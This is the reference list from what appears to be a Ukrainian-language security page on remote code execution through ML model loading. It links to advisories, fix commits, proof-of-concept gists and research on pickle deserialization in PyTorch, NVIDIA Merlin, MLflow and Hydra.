- [5] [Блог ZDI — CVE-2025-23298: отримання віддаленого виконання коду в NVIDIA Merlin](https://www.thezdi.com/blog/2025/9/23/cve-2025-23298-getting-remote-code-execution-in-nvidia-merlin)
- [6] [Рекомендація ZDI: ZDI-25-833](https://www.zerodayinitiative.com/advisories/ZDI-25-833/)
- [7] [Коміт із виправленням Transformers4Rec b7eaea5 (PR #802)](https://github.com/NVIDIA-Merlin/Transformers4Rec/pull/802/commits/b7eaea527d6ef46024f0a5086bce4670cc140903)
- [8] [Уразливий завантажувач до виправлення (gist)](https://gist.github.com/zdi-team/56ad05e8a153c84eb3d742e74400fd10.js)
- [9] [PoC зі шкідливою контрольною точкою (gist)](https://gist.github.com/zdi-team/fde7771bb93ffdab43f15b1ebb85e84f.js)
- [10] [Завантажувач після виправлення (gist)](https://gist.github.com/zdi-team/a0648812c52ab43a3ce1b3a090a0b091.js)
- [11] [Transformers від Hugging Face](https://github.com/huggingface/transformers)
- [12] [Unit 42 — віддалене виконання коду в сучасних форматах і бібліотеках ШІ/МО](https://unit42.paloaltonetworks.com/rce-vulnerabilities-in-ai-python-libraries/)
- [13] [Документація Hydra щодо instantiate](https://hydra.cc/docs/advanced/instantiate_objects/overview/)
- [14] [Коміт із блокувальним списком Hydra (попередження про RCE)](https://github.com/facebookresearch/hydra/commit/4d30546745561adf4e92ad897edb2e340d5685f0)
- [15] [Check Point Research — від SQLi до RCE: експлуатація Checkpointer у LangGraph](https://research.checkpoint.com/2026/from-sqli-to-rce-exploiting-langgraphs-checkpointer/)
- [16] [Перетворення вразливостей Archive Slip на високооплачувані винагороди за помилки в ШІ/МО](https://blog.huntr.com/pivoting-archive-slip-bugs-into-high-value-ai/ml-bounties)
- [17] [Рекомендація Snyk і підтвердження концепції для PyFunc — CVE-2024-37054](https://security.snyk.io/vuln/SNYK-PYTHON-MLFLOW-7210300)
- [18] [Джерело MLflow – PyFunc `model.py`](https://github.com/mlflow/mlflow/blob/master/mlflow/pyfunc/model.py)
- [19] [REST API MLflow – кінцеві точки завантаження та вивантаження артефактів](https://mlflow.org/docs/latest/api_reference/rest-api.html)
- [20] [0xdf – HTB: Розумний найм](https://0xdf.gitlab.io/2026/09/26/htb-smarthire.html)
- [21] [Таксономія ухилення від статичного сканера Binarly MLTracer](https://raw.githubusercontent.com/binarly-io/ai-supply-chain-attacks-research/master/MLTracer/evasion.md)
- [22] [Binarly – виявлення шкідливих моделей за допомогою MLTracer](https://binarly.io/blog/malicious-model-detection-mltracer)
- [23] [Реалізація PyTorch storage `_load_from_bytes`](https://raw.githubusercontent.com/pytorch/pytorch/main/torch/storage.py)
- [24] [Мапінг сумісності CPython pickle `find_class`](https://raw.githubusercontent.com/python/cpython/main/Lib/pickle.py)
- [25] [Мапінг імпорту CPython `_compat_pickle`](https://raw.githubusercontent.com/python/cpython/main/Lib/_compat_pickle.py)
- [26] [API torch.load у PyTorch](https://docs.pytorch.org/docs/stable/generated/torch.load.html)
- [27] [Модуль HTTP-доступу Nginx: правила allow/deny за першим збігом](https://nginx.org/en/docs/http/ngx_http_access_module.html)
{{#include ../banners/hacktricks-training.md}}
